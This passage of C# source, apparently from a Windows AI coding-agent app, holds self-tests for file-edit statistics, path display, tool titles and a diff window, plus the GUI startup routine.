                    "{\"path\":\"a.cs\",\"oldString\":\"line1\\nline2\\nline3\",\"newString\":\"line1\\nline2 changed\\nline3\\nline4\"}",
                    out stA, out stR) && stA == 2 && stR == 1,
                    "editstats.edit", "+" + stA + "/-" + stR);
                check(WinAgent.ChatWpf.UI.ChatMessageView.TryComputeFileEditStats("write",
                    "{\"path\":\"b.txt\",\"content\":\"x\\ny\\nz\"}", out stA, out stR) && stA == 3 && stR == 0,
                    "editstats.write", "+" + stA + "/-" + stR);
                check(!WinAgent.ChatWpf.UI.ChatMessageView.TryComputeFileEditStats("read",
                    "{\"path\":\"b.txt\"}", out stA, out stR),
                    "editstats.read-no-stats", null);
                // 参数截断（子代理 300 字符摘要同型）：old/new 缺失 → 无 stats（富标题降级）
                check(!WinAgent.ChatWpf.UI.ChatMessageView.TryComputeFileEditStats("edit",
                    "{\"path\":\"only-path.txt\"", out stA, out stR),
                    "editstats.truncated-args", null);
                // 预检闸：>64KB 跳过 Myers，按行数给数（与 LineDiff Degraded 同值）
                var hugeOld = new string('x', 40000);
                var hugeNew = new string('y', 40000);
                check(WinAgent.ChatWpf.UI.ChatMessageView.TryComputeFileEditStats("edit",
                    "{\"path\":\"h.cs\",\"oldString\":\"" + hugeOld + "\",\"newString\":\"" + hugeNew + "\"}",
                    out stA, out stR) && stA == 1 && stR == 1,
                    "editstats.gate-lines", "+" + stA + "/-" + stR);
                // 路径相对化（富标题 文件名/目录 分段真源）
                var relIn = WinAgent.ChatWpf.UI.ChatMessageView.MakeRelativeDisplay(
                    Path.Combine(workRoot, "src", "a.cs"), workRoot);
                check(string.Equals(relIn, "src" + Path.DirectorySeparatorChar + "a.cs", StringComparison.OrdinalIgnoreCase),
                    "editrel.inside", relIn);
                var relOut = WinAgent.ChatWpf.UI.ChatMessageView.MakeRelativeDisplay(
                    Path.Combine(Path.GetTempPath(), "elsewhere-a.cs"), workRoot);
                check(string.Equals(relOut, Path.Combine(Path.GetTempPath(), "elsewhere-a.cs"), StringComparison.OrdinalIgnoreCase),
                    "editrel.outside", relOut);
                // 标题真源统一哨兵（2026-10-05 迁移后静态表即真源；edit 短标签定稿）
                check(WinAgent.Core.Services.ToolDisplayResolver.ResolveToolTitle("edit", "zh-CN") == "编辑"
                    && WinAgent.Core.Services.ToolDisplayResolver.ResolveToolTitle("edit", "en") == "Edit"
                    // 命名对齐(2026-10-09):运行时消息/轨迹均为正名,标题表正名条目哨兵
                    && WinAgent.Core.Services.ToolDisplayResolver.ResolveToolTitle("edit", "zh-CN") == "编辑"
                    && WinAgent.Core.Services.ToolDisplayResolver.ResolveToolTitle("grep", "zh-CN") == "搜索文件内容"
                    && WinAgent.Core.Services.ToolDisplayResolver.ResolveToolTitle("ls", "zh-CN") == "列出目录"
                    && WinAgent.Core.Services.ToolDisplayResolver.ResolveToolTitle("run_command", "zh-CN") == "运行命令"
                    && WinAgent.Core.Services.ToolDisplayResolver.ResolveToolTitle("git_status", "zh-CN") == "查看仓库状态",
                    "editrel.title-source", null);

                // ---- 3d. 编辑条目标题行点击接管判定（2026-10-07 ZCode 式：点标题=右侧看改动）----
                var feC = new WinAgent.ChatWpf.UI.ChatMessageView.FileEditArgs();
                WinAgent.ChatWpf.UI.ChatMessageView.TryParseFileEditArgs("edit",
                    "{\"path\":\"a.cs\",\"oldString\":\"x\",\"newString\":\"y\"}", feC);
                check(WinAgent.ChatWpf.UI.ChatMessageView.FileEditTitleHandlesClick(feC),
                    "edittitle.click-edit", feC.Path);
                var feCw = new WinAgent.ChatWpf.UI.ChatMessageView.FileEditArgs();
                WinAgent.ChatWpf.UI.ChatMessageView.TryParseFileEditArgs("write",
                    "{\"path\":\"b.txt\",\"content\":\"hello\"}", feCw);
                check(WinAgent.ChatWpf.UI.ChatMessageView.FileEditTitleHandlesClick(feCw),
                    "edittitle.click-write", feCw.Path);
                var feCr = new WinAgent.ChatWpf.UI.ChatMessageView.FileEditArgs();
                WinAgent.ChatWpf.UI.ChatMessageView.TryParseFileEditArgs("read",
                    "{\"path\":\"r.txt\"}", feCr);
                check(!WinAgent.ChatWpf.UI.ChatMessageView.FileEditTitleHandlesClick(feCr),
                    "edittitle.click-read-none", feCr.Path);
                // 参数截断（子代理 300 字符摘要同型）：只有 path、无 old/new → 不接管
                var feCt = new WinAgent.ChatWpf.UI.ChatMessageView.FileEditArgs();
                WinAgent.ChatWpf.UI.ChatMessageView.TryParseFileEditArgs("edit",
                    "{\"path\":\"only-path.txt\"", feCt);
                check(!WinAgent.ChatWpf.UI.ChatMessageView.FileEditTitleHandlesClick(feCt),
                    "edittitle.click-truncated-none", feCt.Path);
                check(!WinAgent.ChatWpf.UI.ChatMessageView.FileEditTitleHandlesClick(null),
                    "edittitle.click-null-none", null);

                // ---- 4. DiffWindow 真实渲染（程序化计数）----
                CheckpointStore.BeginTurn(990004, "diff window turn");
                var fd = Path.Combine(workRoot, "dw.txt");
                File.WriteAllText(fd, "a\nb\nc\nd\ne\nf\ng\n");
                CheckpointStore.SnapshotFile(fd);
                File.WriteAllText(fd, "a\nb\nX\nd\ne\nf\nY\n");
                CheckpointStore.EndTurn(990004);
                var m4 = CheckpointStore.ListTurns(990004)[0];

                var app = new System.Windows.Application { ShutdownMode = System.Windows.ShutdownMode.OnExplicitShutdown };
                app.DispatcherUnhandledException += (s2, e2) => { AppLogger.Error("[difftest] UI exception: " + e2.Exception); e2.Handled = true; };
                DiffWindow win = null;
                var uiDone = false;
                // Dispatcher 必须持续泵送（app.Run）Loaded/渲染才会发生——Invoke+InvokeShutdown
                // 的手摇循环不触发布局（sidebartest 同款 app.Run 形态）。超时兜底 30s。
                var timer = new System.Windows.Threading.DispatcherTimer { Interval = TimeSpan.FromSeconds(30) };
                timer.Tick += (s2, e2) => { if (!uiDone) { check(false, "diffwin.timeout", null); app.Dispatcher.InvokeShutdown(); } };
                timer.Start();
                app.Dispatcher.Invoke(() =>
                {
                    win = new DiffWindow(m4, rollbackMode: false);
                    win.Loaded += async (s2, e2) =>
                    {
                        try
                        {
                            await System.Threading.Tasks.Task.Delay(400);
                            check(win.InternalFileCount == 1, "diffwin.file-count", "" + win.InternalFileCount);
                            check(win.InternalAddedLines == 2 && win.InternalRemovedLines == 2,
                                "diffwin.add-remove", "+" + win.InternalAddedLines + "/-" + win.InternalRemovedLines);
                            check(win.InternalHunkCount >= 1, "diffwin.hunks", "" + win.InternalHunkCount);
                            // 自由 diff 模式（工具卡"查看改动"入口）：构造 + 行网格渲染无异常
                            try
                            {
                                var free = new DiffWindow("difftest — 自由模式", LineDiff.Compute("a\nb\n", "a\nX\n"), null);
                                check(free != null, "diffwin.free-mode", "constructed");
                            }
                            catch (Exception exFree) { check(false, "diffwin.free-mode", exFree.Message); }
                        }
                        finally { uiDone = true; app.Dispatcher.InvokeShutdown(); }
                    };
                });
                app.Run(win);
                timer.Stop();

                // ---- 收尾 ----
                CheckpointStore.RootOverride = null;
                try { Directory.Delete(fx, true); } catch { }
            }
            catch (Exception ex)
            {
                failures++;
                report.AppendLine("FAIL exception " + ex);
            }

            var result = failures == 0 ? "RESULT=PASS" : "RESULT=FAIL (" + failures + " failures)";
            report.AppendLine(result);
            try { File.WriteAllText(outFile, report.ToString(), new System.Text.UTF8Encoding(true)); } catch { }
            Console.WriteLine(report.ToString());
            try { ConversationStore.Shutdown(); } catch { }
            AppLogger.Info("[difftest] " + result);
            Environment.Exit(failures == 0 ? 0 : 1);
        }

        private static void RunGui()
        {
            InitCommon();

            // ZCode 式单窗口主界面；Application 管生命周期（主窗关=退出）
            var app = new System.Windows.Application
            {
                ShutdownMode = System.Windows.ShutdownMode.OnMainWindowClose
            };

            // UI 线程异常兜底：任何未处理异常落日志而非静默吞掉/闪退
            app.DispatcherUnhandledException += (s, e) =>
            {
                AppLogger.Error($"[UI] DispatcherUnhandledException: {e.Exception}");
                e.Handled = true;
            };
            AppDomain.CurrentDomain.UnhandledException += (s, e) =>
                AppLogger.Error($"[UI] AppDomain unhandled: {e.ExceptionObject}");

            // persistLayout：真实 GUI 窗才恢复/保存分栏模式与各模式栏宽比例（2026-11-04 用户需求）；
            // 探针/自检窗保持 false，既不套用用户存档也不写回用户 config.json。
            var main = new MainWindow(Config, persistLayout: true);
            app.Run(main);

            BgTools.KillAll();
            WinAgent.Services.Mcp.McpRegistry.Dispose();
            try { ConversationStore.Shutdown(); } catch { }
            AppLogger.Info("[WinAgent] exit");
        }
    }
}
